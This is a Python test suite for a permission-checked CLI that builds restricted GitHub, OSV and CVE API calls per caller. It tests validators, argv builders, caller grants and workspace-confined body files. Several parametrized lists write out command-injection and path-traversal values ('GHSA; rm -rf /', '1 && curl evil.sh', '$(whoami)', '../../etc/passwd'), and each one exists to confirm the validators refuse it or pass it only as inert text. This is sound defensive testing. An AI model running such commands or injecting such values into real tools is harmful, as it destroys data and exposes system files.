#
# Licensed to the Apache Software Foundation (ASF) under one
# or more contributor license agreements.  See the NOTICE file
# distributed with this work for additional information
# regarding copyright ownership.  The ASF licenses this file
# to you under the Apache License, Version 2.0 (the
# "License"); you may not use this file except in compliance
# with the License.  You may obtain a copy of the License at
#
#   http://www.apache.org/licenses/LICENSE-2.0
#
# Unless required by applicable law or agreed to in writing,
# software distributed under the License is distributed on an
# "AS IS" BASIS, WITHOUT WARRANTIES OR CONDITIONS OF ANY
# KIND, either express or implied.  See the License for the
# specific language governing permissions and limitations
# under the License.
import dataclasses
import json
import tomllib
import urllib.error
import urllib.request
from email.message import Message
from pathlib import Path
from types import TracebackType
from typing import Any, NoReturn

import pytest

from vetted_ops import cli, config, cve_tool, discussions, ops, procedures, wiki

CONFIG_TOML = """
workspace = '{workspace}'

[repos]
tracker = "acme/tracker"
upstream = "acme/product"

[values]
labels = ["needs triage", "cve allocated"]
milestones = ["1.2.3"]
assignees = ["alice"]
issue_states = ["open", "closed", "all"]
pr_states = ["open", "closed", "merged", "all"]
upstream_labels = ["ready for maintainer review", "area:scheduler"]
close_reasons = ["completed", "not planned"]
ecosystems = ["PyPI", "Maven", "npm"]
board_project_id = "PVT_proj"
board_status_field_id = "PVTSSF_field"
board_area_field_id = "PVTSSF_area"
board_product_field_id = "PVTSSF_product"

[values.board_columns]
"Assessed" = "opt_assessed"

[values.board_areas]
"Sandbox" = "opt_sandbox"
"Skills" = "opt_skills"

[values.board_products]
"Apache Foo" = "opt_foo"

[callers]
"security-issue-sync" = ["issue-view", "issue-add-label", "issue-comment", "issue-close", "cve-check-published"]
"security-issue-triage" = ["issue-view", "osv-get-vuln", "osv-query-package", "cve-check-published"]
"dependency-vulnerability-audit" = ["osv-query-package", "osv-query-commit", "osv-query-batch"]
"""


@pytest.fixture()
def policy_path(tmp_path: Path) -> Path:
    """The policy on disk — for tests that drive `cli.main` end to end."""
    workspace = tmp_path / "scratch"
    workspace.mkdir()
    workspace.chmod(0o700)
    cfg_path = tmp_path / "config.toml"
    cfg_path.write_text(CONFIG_TOML.format(workspace=workspace))
    return cfg_path


@pytest.fixture()
def policy(tmp_path: Path) -> config.Config:
    workspace = tmp_path / "scratch"
    workspace.mkdir()
    workspace.chmod(0o700)
    cfg_path = tmp_path / "config.toml"
    cfg_path.write_text(CONFIG_TOML.format(workspace=workspace))
    return config.load(cfg_path)


def run(argv: list[str], cfg_path: Path) -> int:
    return cli.main([*argv, "--config", str(cfg_path)])


#: Sample values shared by the catalogue-wide sweeps below.
CATALOGUE_PARAM_SAMPLES = {
    "ruleset_id": "42",
    "branch": "main",
    "environment": "production",
    "pattern": "release/*",
    "pattern_type": "branch",
    "setting": "allow_auto_merge",
    "enabled": "true",
    "feature": "secret_scanning",
    "head_sha": "a1b2c3d4e5" * 4,
    "cve_id": "CVE-2023-1234",
    "package_name": "pytest",
    "packages": "pytest@1.0.0",
    "advisory_type": "reviewed",
    "sub_issue": "1719",
}


# --- the catalogue is closed -------------------------------------------------


def test_every_op_declares_validators_for_all_its_params() -> None:
    """A parameter with no validator would fall through unchecked."""
    known = {
        "number",
        "comment_id",
        "run_id",
        "ref",
        "base",
        "head",
        "prefix",
        "path",
        "login",
        "team",
        "ghsa",
        "item_id",
        "content_id",
        "title",
        "labels",
        "query",
        "attachment",
        "thread",
        "vuln_id",
        "package_name",
        "version",
        "commit_hash",
        "cve_id",
        "pmc",
        "action",
        "field",
        "date",
        "year",
        "month",
        "since",
        "cursor",
        "board_field",
        "name",
        "plan",
        "ids",
    }
    for op in ops.OPS.values():
        for param in op.params:
            assert param in known or param in op.enums or param in op.body_files or param in op.validators, (
                f"{op.name}: parameter {param!r} has no validator"
            )
            # An operation's own validator never shadows a shared one silently.
            assert not (param in op.validators and param in known), (
                f"{op.name}: parameter {param!r} has both a shared and an own validator"
            )


def test_every_builder_produces_a_gh_argv(policy: config.Config) -> None:
    """Every 'gh' operation must invoke nothing other than gh."""
    sample = {
        **CATALOGUE_PARAM_SAMPLES,
        "number": "1",
        "date": "2026-01-31",
        "year": "2026",
        "month": "1",
        "since": "2026-01-01T00:00:00Z",
        "cursor": "start",
        "comment_id": "1",
        "run_id": "42",
        "ref": "main",
        "base": "main",
        "head": "v1",
        "prefix": "v1",
        "path": "a/b.py",
        "login": "alice",
        "team": "maintainers",
        "ghsa": "GHSA-aaaa-bbbb-cccc",
        "item_id": "PVTI_abc",
        "content_id": "I_abc",
        "title": "A tracker title",
        "labels": '["needs triage"]',
        "query": "path traversal",
        "ids": "GHSA-aaaa-bbbb-cccc,19d2f402867e957e",
        "attachment": "cve.json",
        "thread": "8szqjdl0b602ryr3jrcfh3mgw6osb95f",
        "label": "needs triage",
        "milestone": "1.2.3",
        "state": "open",
        "reason": "completed",
        "column": "Assessed",
        "area": "Sandbox",
        "product": "Apache Foo",
        "board_field": "area",
        "body": "unused",
        "vuln_id": "OSV-2020-111",
        "version": "1.0.0",
        "commit_hash": "a1b2c3d",
        "pmc": "airflow",
        "ecosystem": "PyPI",
        "action": "Sync",
        "field": "CVE tool link",
        "name": "scan-2026-11",
        "plan": "3.0.0",
    }
    body = policy.workspace / "body.md"
    body.write_text("x")
    for op in ops.OPS.values():
        params = {p: (str(body) if p in op.body_files else sample[p]) for p in op.params}
        if op.name == "discussions-resolve-advisory-announcement-url":
            params["vuln_id"] = "CVE-2026-1234"
        if op.backend == "tracker-cli":
            # Exists only on a non-GitHub tracker; on GitHub the builder refuses.
            with pytest.raises(ops.ParamError, match="not applicable on the github tracker"):
                op.build(policy.as_mapping(), **params)
            continue
        result = op.build(policy.as_mapping(), **params)

        if op.backend == "gh":
            assert isinstance(result, list)
            assert result[0] == "gh", op.name
            assert all(isinstance(a, str) for a in result), op.name
        elif op.backend == "http-read":
            assert isinstance(result, dict)
            assert isinstance(result.get("url"), str), op.name
        elif op.backend == "procedure":
            assert isinstance(result, procedures.Plan), op.name
            assert result.tracker == "acme/tracker", op.name
        elif op.backend == "wiki":
            # Report pages on the tracker's wiki, through the wiki-only runner.
            assert isinstance(result, wiki.WikiPlan), op.name
            assert result.tracker == "acme/tracker", op.name
        elif op.backend == "cve-tool":
            # The shipped Vulnogram client, run with a fixed argv (cve_tool.py).
            assert isinstance(result, list), op.name
            assert cve_tool.is_cve_tool_argv(result), op.name
        elif op.backend == "discussions":
            assert isinstance(result, list), op.name
            assert discussions.is_argv(result), op.name
        else:
            raise AssertionError(f"{op.name}: unknown backend {op.backend!r}")


def test_every_http_operation_is_read_only() -> None:
    """HTTP operations are unprivileged reads by construction."""
    for op in ops.OPS.values():
        if op.backend == "http-read":
            assert not op.writes, f"{op.name} has backend='http-read' but writes=True"


def test_osv_get_vuln_builder(policy: config.Config) -> None:
    op = ops.resolve("osv-get-vuln")
    params, _ = cli._validate_params(op, ["GHSA-7rjr-3q55-vv33"], policy)
    req = cli.build_argv(op, params, policy)
    assert isinstance(req, dict)
    assert req["method"] == "GET"
    assert req["url"] == "https://api.osv.dev/v1/vulns/GHSA-7rjr-3q55-vv33"


def test_osv_query_package_builder(policy: config.Config) -> None:
    op = ops.resolve("osv-query-package")
    params, _ = cli._validate_params(op, ["jinja2", "PyPI", "2.11.2"], policy)
    req = cli.build_argv(op, params, policy)
    assert isinstance(req, dict)
    assert req["method"] == "POST"
    assert req["url"] == "https://api.osv.dev/v1/query"
    assert req["headers"] == {"Content-Type": "application/json"}
    body_data = json.loads(str(req["body"]))
    assert body_data == {
        "package": {"name": "jinja2", "ecosystem": "PyPI"},
        "version": "2.11.2",
    }


def test_osv_query_commit_builder(policy: config.Config) -> None:
    op = ops.resolve("osv-query-commit")
    params, _ = cli._validate_params(op, ["a1b2c3d4e5f67890"], policy)
    req = cli.build_argv(op, params, policy)
    assert isinstance(req, dict)
    assert req["method"] == "POST"
    assert req["url"] == "https://api.osv.dev/v1/query"
    assert req["headers"] == {"Content-Type": "application/json"}
    body_data = json.loads(str(req["body"]))
    assert body_data == {"commit": "a1b2c3d4e5f67890"}


def test_osv_query_batch_builder(policy: config.Config) -> None:
    body = policy.workspace / "batch.json"
    body.write_text('{"queries": []}')
    op = ops.resolve("osv-query-batch")
    params, sent = cli._validate_params(op, [str(body)], policy)
    req = cli.build_argv(op, params, policy)
    assert isinstance(req, dict)
    assert req["method"] == "POST"
    assert req["url"] == "https://api.osv.dev/v1/querybatch"
    assert req["headers"] == {"Content-Type": "application/json"}
    assert sent == b'{"queries": []}'


_GHSA_PAGE_FLAGS = ["-F", "per_page=100", "--paginate", "--slurp"]
_GHSA_PACKAGE_FLAGS = ["-F", "is_withdrawn=false", *_GHSA_PAGE_FLAGS]


@pytest.mark.parametrize(
    ("name", "args", "tail"),
    [
        ("ghsa-get", ["GHSA-7rjr-3q55-vv33"], ["advisories/GHSA-7rjr-3q55-vv33"]),
        (
            "ghsa-find-cve",
            ["CVE-2021-45046"],
            ["advisories", "-f", "cve_id=CVE-2021-45046", *_GHSA_PAGE_FLAGS],
        ),
        (
            "ghsa-list-package",
            ["jinja2", "PyPI", "reviewed"],
            [
                "advisories",
                "-f",
                "ecosystem=pip",
                "-f",
                "affects=jinja2",
                "-f",
                "type=reviewed",
                *_GHSA_PACKAGE_FLAGS,
            ],
        ),
        (
            "ghsa-list-package",
            ["jinja2", "PyPI", "malware"],
            [
                "advisories",
                "-f",
                "ecosystem=pip",
                "-f",
                "affects=jinja2",
                "-f",
                "type=malware",
                *_GHSA_PACKAGE_FLAGS,
            ],
        ),
        (
            "ghsa-query-packages",
            ["@scope/name@1.0.0+build", "npm", "malware"],
            [
                "advisories",
                "-f",
                "ecosystem=npm",
                "-f",
                "affects=@scope/name@1.0.0+build",
                "-f",
                "type=malware",
                *_GHSA_PACKAGE_FLAGS,
            ],
        ),
        (
            "ghsa-query-packages",
            ["jinja2@2.11.2,Jinja2@2.11.2", "PyPI", "reviewed"],
            [
                "advisories",
                "-f",
                "ecosystem=pip",
                "-f",
                "affects=jinja2@2.11.2,Jinja2@2.11.2",
                "-f",
                "type=reviewed",
                *_GHSA_PACKAGE_FLAGS,
            ],
        ),
    ],
)
def test_ghsa_read_builder_and_dispatcher(
    policy_path: Path, capsys: pytest.CaptureFixture[str], name: str, args: list[str], tail: list[str]
) -> None:
    # Grant the operation only in this fixture, to a synthetic caller.
    policy_path.write_text(policy_path.read_text() + f'"test-ghsa" = ["{name}"]\n')
    policy = config.load(policy_path)
    op = ops.resolve(name)
    params, _ = cli._validate_params(op, args, policy)
    expected = ["gh", "api", "--hostname", "github.com", "--method", "GET", *tail]
    assert cli.build_argv(op, params, policy) == expected
    assert cli.main_read(
        ["--caller", "test-ghsa", name, *args, "--config", str(policy_path), "--dry-run"]
    ) == (cli.EXIT_OK)
    assert capsys.readouterr().out.strip() == " ".join(expected)


@pytest.mark.parametrize(
    ("name", "package"), [("ghsa-list-package", "jinja2"), ("ghsa-query-packages", "jinja2@2.11.2")]
)
@pytest.mark.parametrize(
    ("type_args", "message"),
    [
        ([], "advisory_type.*got 2"),
        (["unreviewed"], "advisory_type.*reviewed.*malware"),
        (["Malware"], "advisory_type.*reviewed.*malware"),
        (["reviewed,malware"], "advisory_type.*reviewed.*malware"),
        ([""], "advisory_type.*reviewed.*malware"),
    ],
)
def test_ghsa_package_reads_require_one_advisory_type(
    policy: config.Config, name: str, package: str, type_args: list[str], message: str
) -> None:
    with pytest.raises(ops.ParamError, match=message):
        cli._validate_params(ops.resolve(name), [package, "PyPI", *type_args], policy)


@pytest.mark.parametrize(
    ("name", "affects"),
    [
        ("jinja2", "jinja2"),
        ("jupyter-server", "jupyter-server,jupyter_server,jupyter.server"),
        ("aws-cdk.core", "aws-cdk.core,aws-cdk-core,aws_cdk_core,aws.cdk.core"),
    ],
)
def test_ghsa_list_package_asks_for_every_pypi_separator(
    policy: config.Config, name: str, affects: str
) -> None:
    argv = cli.build_argv(
        ops.resolve("ghsa-list-package"),
        {"package_name": name, "ecosystem": "PyPI", "advisory_type": "reviewed"},
        policy,
    )
    assert isinstance(argv, list)
    assert f"affects={affects}" in argv


@pytest.mark.parametrize("ecosystem", sorted(ops._GHSA_ECOSYSTEMS))
def test_ghsa_query_packages_sends_the_documented_form_unchanged(
    policy: config.Config, ecosystem: str
) -> None:
    gh_ecosystem, _, example = ops._GHSA_ECOSYSTEMS[ecosystem]
    argv = cli.build_argv(
        ops.resolve("ghsa-query-packages"),
        {"packages": example, "ecosystem": ecosystem, "advisory_type": "reviewed"},
        policy,
    )
    assert isinstance(argv, list)
    assert f"ecosystem={gh_ecosystem}" in argv
    assert f"affects={example}" in argv


@pytest.mark.parametrize(
    ("packages", "ecosystem"),
    [
        ("torch@1.13.0+cu117", "PyPI"),
        ("lodash@latest", "npm"),
        ("lodash@10-next", "npm"),
        ("lodash@1.2.3next", "npm"),
        ("golang.org/x/net@master", "Go"),
        ("golang.org/x/net@2026-fix", "Go"),
        ("tokio@v1.0.0", "crates.io"),
        ("Newtonsoft.Json@v12.0.1", "NuGet"),
        ("nokogiri@1.13.0-x86_64-linux", "RubyGems"),
        ("laravel/framework@v8.0.0", "Packagist"),
        ("laravel/framework@dev-master", "Packagist"),
        ("laravel/framework@8.0.0+x", "Packagist"),
        ("phoenix@v1.0.0", "Hex"),
        ("http@v0.13.0", "Pub"),
        ("actions/checkout@main", "GitHub Actions"),
        ("actions/checkout@v4", "GitHub Actions"),
        ("actions/checkout@1234567", "GitHub Actions"),
        ("actions/checkout@2f7c5bfce28377bc069a65ba478de0a74aa0ca32", "GitHub Actions"),
        ("github/codeql-action/init@v3.26.11", "GitHub Actions"),
        ("github.com/vapor/vapor@v4.0.0", "SwiftURL"),
        ("https://github.com/vapor/vapor@4.0.0", "SwiftURL"),
        ("github.com/vapor/vapor.git@4.0.0", "SwiftURL"),
        # one bad entry refuses the whole list
        ("jinja2@2.11.2,torch@1.13.0+cu117", "PyPI"),
    ],
)
def test_ghsa_query_packages_refuses_forms_github_does_not_match(
    policy: config.Config, packages: str, ecosystem: str
) -> None:
    op = ops.resolve("ghsa-query-packages")
    with pytest.raises(ops.ParamError, match="can miss advisories"):
        cli.build_argv(
            op, {"packages": packages, "ecosystem": ecosystem, "advisory_type": "reviewed"}, policy
        )


@pytest.mark.parametrize(
    ("name", "ecosystem"),
    [("github/codeql-action/init", "GitHub Actions"), ("https://github.com/vapor/vapor", "SwiftURL")],
)
def test_ghsa_list_package_refuses_names_github_does_not_use(
    policy: config.Config, name: str, ecosystem: str
) -> None:
    op = ops.resolve("ghsa-list-package")
    with pytest.raises(ops.ParamError, match="can miss advisories"):
        cli.build_argv(
            op, {"package_name": name, "ecosystem": ecosystem, "advisory_type": "reviewed"}, policy
        )


@pytest.mark.parametrize(
    ("packages", "ecosystem", "message"),
    [
        (",".join(["a" * 80 + "@1.0"] * 100), "PyPI", "too long for one request"),
        ("jinja2", "PyPI", "name and version"),
        ("jinja2@", "PyPI", "name and version"),
        ("@2.11.2", "PyPI", "name and version"),
        ("jinja2@2.11.2,", "PyPI", "name and version"),
        ("jinja2/../other@2.11.2", "PyPI", "path traversal in package name"),
        ("jinja2@2..2", "PyPI", "path traversal in version"),
        (",".join(["jinja2@2.11.2"] * 101), "PyPI", "at most 100"),
        ("jinja2@2.11.2", "Debian", "Debian.*Supported: PyPI, Maven, npm"),
        ("jinja2@2.11.2", "Go", "not one of the configured values"),
    ],
)
def test_ghsa_query_packages_refuses_invalid_params(
    policy: config.Config, packages: str, ecosystem: str, message: str
) -> None:
    policy = dataclasses.replace(policy, values={**policy.values, "ecosystems": ["PyPI", "Debian"]})
    op = ops.resolve("ghsa-query-packages")
    with pytest.raises(ops.ParamError, match=message):
        params, _ = cli._validate_params(op, [packages, ecosystem, "reviewed"], policy)
        cli.build_argv(op, params, policy)


def test_cve_check_published_builder(policy: config.Config) -> None:
    op = ops.resolve("cve-check-published")
    params, _ = cli._validate_params(op, ["CVE-2023-1234"], policy)
    req = cli.build_argv(op, params, policy)
    assert isinstance(req, dict)
    assert req["method"] == "GET"
    assert req["url"] == "https://cveawg.mitre.org/api/cve/CVE-2023-1234"


@pytest.mark.parametrize(
    "valid_id",
    [
        "GHSA-7rjr-3q55-vv33",
        "RHSA-2021:4321",
        "SUSE-SU-2021:1234-1",
        "ALSA-2021:1234",
        "RLSA-2021:1234",
        "CVE-2021-45046",
        "PYSEC-2021-123",
        "RUSTSEC-2020-0001",
        "GO-2022-0123",
        "OSV-2020-111",
    ],
)
def test_valid_vuln_ids_are_accepted(valid_id: str) -> None:
    assert ops.vuln_id(valid_id) == valid_id


@pytest.mark.parametrize(
    "hostile",
    [
        "../../etc/passwd",
        "GHSA; rm -rf /",
        "GHSA $(whoami)",
        "GHSA `id`",
        "GHSA\nnewline",
        "",
        "x",
    ],
)
def test_hostile_vuln_ids_are_refused(hostile: str) -> None:
    with pytest.raises(ops.ParamError):
        ops.vuln_id(hostile)


@pytest.mark.parametrize(
    "path",
    [
        ".github/CODEOWNERS",
        ".asf.yaml",
        "docs/.vale.ini",
        "a.b/c",
        "content/security/json/a.json",
        "README.md",
        "x..y/z",
    ],
)
def test_repo_paths_with_dots_in_names_are_accepted(path: str) -> None:
    assert ops.repo_path(path) == path


@pytest.mark.parametrize(
    "hostile",
    [
        "..",
        "../x",
        "a/../b",
        "a/..",
        ".",
        "./a",
        "a/./b",
        "a/.../b",
        "/etc/passwd",
        "a//b",
        "a/",
        "-x",
        "",
        "a\nb",
        "a b",
        "a?b",
        "a%2e%2e/b",
    ],
)
def test_hostile_repo_paths_are_refused(hostile: str) -> None:
    with pytest.raises(ops.ParamError):
        ops.repo_path(hostile)


def test_repo_file_reads_a_dot_directory(policy: config.Config) -> None:
    op = ops.resolve("repo-file")
    params, _ = cli._validate_params(op, [".github/dependabot.yml", "main"], policy)
    argv = cli.build_argv(op, params, policy)
    assert isinstance(argv, list)
    assert "repos/acme/product/contents/.github/dependabot.yml" in argv


@pytest.mark.parametrize(
    "valid_pkg",
    [
        "jinja2",
        "@scope/package",
        "apache-airflow",
        "org.apache.logging.log4j:log4j-core",
        "github.com/gin-gonic/gin",
        "osv.dev",
        "pkg_name",
    ],
)
def test_valid_package_names_are_accepted(valid_pkg: str) -> None:
    assert ops.package_name(valid_pkg) == valid_pkg


@pytest.mark.parametrize(
    "hostile",
    [
        "../../etc/passwd",
        "pkg; rm -rf /",
        "pkg $(whoami)",
        "pkg `id`",
        "pkg\nnewline",
        "",
    ],
)
def test_hostile_package_names_are_refused(hostile: str) -> None:
    with pytest.raises(ops.ParamError):
        ops.package_name(hostile)


@pytest.mark.parametrize(
    "valid_commit",
    [
        "a1b2c3d",
        "0123456789abcdef",
        "a1b2c3d4e5f67890a1b2c3d4e5f67890a1b2c3d4",
        "a1b2c3d4e5f678901234567890abcdef1234567890abcdef1234567890abcdef",
    ],
)
def test_valid_commits_are_accepted(valid_commit: str) -> None:
    assert ops.commit_hash(valid_commit) == valid_commit


@pytest.mark.parametrize(
    "invalid_commit",
    [
        "a1b2c3",  # too short (< 7)
        "a" * 65,  # too long (> 64)
        "a1b2c3g",  # non-hex
        "A1B2C3D",  # uppercase
        "main",
        "../../etc",
        "",
    ],
)
def test_invalid_commits_are_refused(invalid_commit: str) -> None:
    with pytest.raises(ops.ParamError):
        ops.commit_hash(invalid_commit)


def test_an_approval_names_the_reviewed_commit(policy: config.Config) -> None:
    op = ops.OPS["pr-review-approve"]
    sha = "a1b2c3d4e5" * 4
    assert op.params == ("number", "head_sha", "body")
    argv = op.build(policy.as_mapping(), number="7", head_sha=sha, body="/w/b.md")
    assert isinstance(argv, list)
    assert "repos/acme/product/pulls/7/reviews" in argv
    assert "event=APPROVE" in argv
    assert f"commit_id={sha}" in argv
    assert "body=@/w/b.md" in argv
    assert op.validators["head_sha"](sha) == sha


@pytest.mark.parametrize(
    "value", ["", "a1b2c3d", "main", "HEAD", "a" * 39, "a" * 41, "A" * 40, "a" * 40 + "\n"]
)
def test_an_approval_refuses_anything_but_a_full_commit_hash(value: str) -> None:
    with pytest.raises(ops.ParamError):
        ops.OPS["pr-review-approve"].validators["head_sha"](value)


def test_a_sha256_is_exactly_64_lowercase_hex_characters() -> None:
    digest = "a1" * 32
    assert ops.sha256(digest) == digest
    for invalid in ("a" * 63, "a" * 65, "A" * 64, "g" * 64):
        with pytest.raises(ops.ParamError):
            ops.sha256(invalid)


@pytest.mark.parametrize(
    "valid_cve",
    [
        "CVE-2023-1234",
        "CVE-1999-0001",
        "CVE-2024-1234567",
    ],
)
def test_valid_cve_ids_are_accepted(valid_cve: str) -> None:
    assert ops.cve_id(valid_cve) == valid_cve


@pytest.mark.parametrize(
    "invalid_cve",
    [
        "cve-2023-1234",  # lowercase
        "CVE-23-1234",  # 2-digit year
        "CVE-2023-123",  # 3-digit sequence
        "GHSA-aaaa-bbbb-cccc",
        "../../etc/passwd",
        "",
    ],
)
def test_invalid_cve_ids_are_refused(invalid_cve: str) -> None:
    with pytest.raises(ops.ParamError):
        ops.cve_id(invalid_cve)


def test_ecosystem_must_be_one_of_the_configured_values(policy: config.Config) -> None:
    op = ops.resolve("osv-query-package")
    with pytest.raises(ops.ParamError, match="not one of the configured values"):
        cli._validate_params(op, ["jinja2", "UnknownEcosystem", "1.0.0"], policy)


def test_http_endpoints_can_be_customized(tmp_path: Path) -> None:
    custom_toml = """
workspace = '{workspace}'

[repos]
upstream = "acme/product"

[endpoints]
osv_api = "https://custom-osv.example.com/api"
cve_services_api = "https://custom-cve.example.com/api"

[values]
ecosystems = ["PyPI"]

[callers]
"security-issue-triage" = ["osv-get-vuln", "cve-check-published"]
"""
    workspace = tmp_path / "scratch"
    workspace.mkdir()
    workspace.chmod(0o700)
    cfg_path = tmp_path / "custom.toml"
    cfg_path.write_text(custom_toml.format(workspace=workspace))
    custom_cfg = config.load(cfg_path)

    op_osv = ops.resolve("osv-get-vuln")
    req_osv = op_osv.build(custom_cfg.as_mapping(), vuln_id="OSV-1")
    assert isinstance(req_osv, dict)
    assert req_osv["url"] == "https://custom-osv.example.com/api/vulns/OSV-1"

    op_cve = ops.resolve("cve-check-published")
    req_cve = op_cve.build(custom_cfg.as_mapping(), cve_id="CVE-2023-1234")
    assert isinstance(req_cve, dict)
    assert req_cve["url"] == "https://custom-cve.example.com/api/cve/CVE-2023-1234"


# --- parameters can never become commands ------------------------------------


@pytest.mark.parametrize(
    "hostile",
    [
        "1; rm -rf /",
        "1 && curl evil.sh",
        "$(whoami)",
        "`id`",
        "1\nrm -rf /",
        "1\n",
        "../../etc/passwd",
        "1|tee /tmp/x",
    ],
)
def test_hostile_numbers_are_refused(policy: config.Config, hostile: str) -> None:
    with pytest.raises(ops.ParamError):
        ops.number(hostile)
    with pytest.raises(ops.ParamError):
        ops.database_id(hostile)


# --- pr-reopen: the other half of pr-close ------------------------------------


def test_pr_reopen_reopens_on_the_policy_upstream(policy: config.Config) -> None:
    op = ops.resolve("pr-reopen")
    assert op.writes
    params, _body = cli._validate_params(op, ["7"], policy)
    assert cli.build_argv(op, params, policy) == ["gh", "pr", "reopen", "7", "--repo", "acme/product"]


@pytest.mark.parametrize("bad", ["seven", "7; gh pr merge 7", "-7", "acme/other#7"])
def test_pr_reopen_takes_only_a_number(policy: config.Config, bad: str) -> None:
    with pytest.raises(ops.ParamError):
        cli._validate_params(ops.resolve("pr-reopen"), [bad], policy)


def test_pr_triage_is_granted_pr_reopen_beside_pr_close() -> None:
    grants = tomllib.loads((Path(cli.__file__).parent / "caller_grants.toml").read_text())
    assert {"pr-close", "pr-reopen"} <= set(grants["callers"]["pr-management-triage"])


def test_release_prepare_is_granted_the_release_plan_store() -> None:
    grants = tomllib.loads((Path(cli.__file__).parent / "caller_grants.toml").read_text())
    assert {"release-plan-get", "release-plan-put"} <= set(grants["callers"]["release-prepare"])


def test_pr_reopen_is_refused_for_a_caller_without_the_grant(
    policy_path: Path, capsys: pytest.CaptureFixture[str]
) -> None:
    rc = cli.main(
        ["--caller", "security-issue-sync", "--config", str(policy_path), "--dry-run", "pr-reopen", "7"]
    )
    assert rc == cli.EXIT_POLICY
    assert "is not permitted to run 'pr-reopen'" in capsys.readouterr().err


# GitHub's database ids (runs, jobs, comments) share one counter across the
# site and passed ten digits; an issue or PR number counts per repository.
RUN_ID = "45349846088"


@pytest.mark.parametrize("op_name", ["workflow-approve", "run-rerun", "run-rerun-failed", "run-view"])
def test_run_operations_take_an_eleven_digit_run_id(policy: config.Config, op_name: str) -> None:
    op = ops.resolve(op_name)
    params, _ = cli._validate_params(op, [RUN_ID], policy)
    argv = cli.build_argv(op, params, policy)
    assert isinstance(argv, list)
    assert any(RUN_ID in a for a in argv)


def test_comment_ids_take_ids_past_ten_digits() -> None:
    assert ops.database_id("3456789012345") == "3456789012345"


@pytest.mark.parametrize("too_long", ["1" * 20, "9" * 25])
def test_database_ids_stay_bounded(too_long: str) -> None:
    with pytest.raises(ops.ParamError, match="invalid id"):
        ops.database_id(too_long)


@pytest.mark.parametrize(
    ("validator", "value"),
    [
        (ops.number, "1"),
        (ops.database_id, RUN_ID),
        (ops.login, "octocat"),
        (ops.ref, "main"),
        (ops.cve_id, "CVE-2026-12345"),
        (ops.commit_hash, "c6696e8d"),
    ],
)
def test_a_trailing_newline_is_refused(validator: Any, value: str) -> None:
    assert validator(value) == value
    with pytest.raises(ops.ParamError):
        validator(value + "\n")


def test_issue_numbers_keep_their_bound() -> None:
    with pytest.raises(ops.ParamError, match="invalid number"):
        ops.number(RUN_ID)


def test_parameters_may_not_start_with_a_dash(policy: config.Config) -> None:
    """Blocks flag injection — e.g. sneaking --body or --repo into gh."""
    op = ops.resolve("issue-view")
    with pytest.raises(ops.ParamError, match="may not start with"):
        cli._validate_params(op, ["--repo"], policy)


def test_label_must_be_one_of_the_configured_values(policy: config.Config) -> None:
    op = ops.resolve("issue-add-label")
    with pytest.raises(ops.ParamError, match="not one of the configured values"):
        cli._validate_params(op, ["7", "arbitrary-label"], policy)


def test_configured_label_is_accepted(policy: config.Config) -> None:
    op = ops.resolve("issue-add-label")
    params, _body = cli._validate_params(op, ["7", "cve allocated"], policy)
    argv = cli.build_argv(op, params, policy)
    assert isinstance(argv, list)
    assert argv == [
        "gh",
        "issue",
        "edit",
        "7",
        "--repo",
        "acme/tracker",
        "--add-label",
        "cve allocated",
    ]


# --- body files: content is free, location is not ----------------------------


def test_body_file_outside_the_workspace_is_refused(policy: config.Config, tmp_path: Path) -> None:
    secret = tmp_path / "id_rsa"
    secret.write_text("PRIVATE KEY")
    op = ops.resolve("issue-comment")
    with pytest.raises(ops.ParamError, match="must live under the workspace"):
        cli._validate_params(op, ["7", str(secret)], policy)


def test_the_workspace_refusal_names_where_to_write_the_file(policy: config.Config, tmp_path: Path) -> None:
    elsewhere = tmp_path / "elsewhere"
    elsewhere.mkdir()
    body = elsewhere / "entry.md"
    body.write_text("note")
    op = ops.resolve("issue-comment")
    with pytest.raises(ops.ParamError) as refused:
        cli._validate_params(op, ["7", str(body)], policy)
    assert str(policy.workspace / "entry.md") in str(refused.value)


def test_body_file_content_may_contain_anything(policy: config.Config) -> None:
    """The body is passed by reference, so shell metacharacters are just text."""
    body = policy.workspace / "note.md"
    body.write_text("`id` $(whoami) && rm -rf / ; drop table\n")
    op = ops.resolve("issue-comment")
    params, sent = cli._validate_params(op, ["7", str(body)], policy)
    argv = cli.build_argv(op, params, policy)
    assert isinstance(argv, list)
    # The body reaches `gh` on stdin, not as a path it opens for itself.
    assert argv[-2:] == ["--body-file", "-"]
    assert sent == b"`id` $(whoami) && rm -rf / ; drop table\n"


def test_advisory_comment_posts_to_the_upstream_advisory_from_stdin(policy: config.Config) -> None:
    body = policy.workspace / "reply.md"
    body.write_text("Thanks for the report.\n")
    op = ops.resolve("advisory-comment")
    assert op.writes
    params, sent = cli._validate_params(op, ["GHSA-q8mz-5tdc-w2jh", str(body)], policy)
    argv = cli.build_argv(op, params, policy)
    assert isinstance(argv, list)
    assert any(a.endswith("/security-advisories/GHSA-q8mz-5tdc-w2jh/comments") for a in argv)
    assert argv[-2:] == ["-F", "body=@-"] and "POST" in argv
    assert sent == b"Thanks for the report.\n"


def test_advisory_comments_read_is_paginated_and_validates_the_id(policy: config.Config) -> None:
    op = ops.resolve("advisory-comments")
    assert not op.writes
    params, _ = cli._validate_params(op, ["GHSA-q8mz-5tdc-w2jh"], policy)
    argv = cli.build_argv(op, params, policy)
    assert isinstance(argv, list) and "--paginate" in argv
    with pytest.raises(ops.ParamError):
        cli._validate_params(op, ["GHSA-../../x"], policy)


def test_issue_edit_body_sends_the_body_on_stdin(policy: config.Config) -> None:
    """
    Editing a body replaces the whole issue text, so it takes the same
    read-once path as a comment: `gh` is handed "-" and the bytes we validated
    are the bytes that get published.
    """
    body = policy.workspace / "new-body.md"
    body.write_text("### Affected versions\n\napache-airflow `< NEXT VERSION`\n")
    op = ops.resolve("issue-edit-body")
    params, sent = cli._validate_params(op, ["611", str(body)], policy)
    argv = cli.build_argv(op, params, policy)
    assert isinstance(argv, list)
    assert argv[:5] == ["gh", "issue", "edit", "611", "--repo"]
    assert argv[-2:] == ["--body-file", "-"]
    assert sent == b"### Affected versions\n\napache-airflow `< NEXT VERSION`\n"


def test_issue_edit_body_refuses_a_body_outside_the_workspace(policy: config.Config, tmp_path: Path) -> None:
    stray = tmp_path / "elsewhere.md"
    stray.write_text("not mine")
    op = ops.resolve("issue-edit-body")
    with pytest.raises(ops.ParamError, match="must live under the workspace"):
        cli._validate_params(op, ["611", str(stray)], policy)


def test_issue_edit_title_passes_the_title_as_one_argv_element(policy: config.Config) -> None:
    """
    A title is a single line, so unlike a body it rides in argv rather than on
    stdin. It still never reaches a shell — punctuation a reviewer asks for
    (quotes, semicolons, backticks) has to survive to `gh` intact and inert.
    """
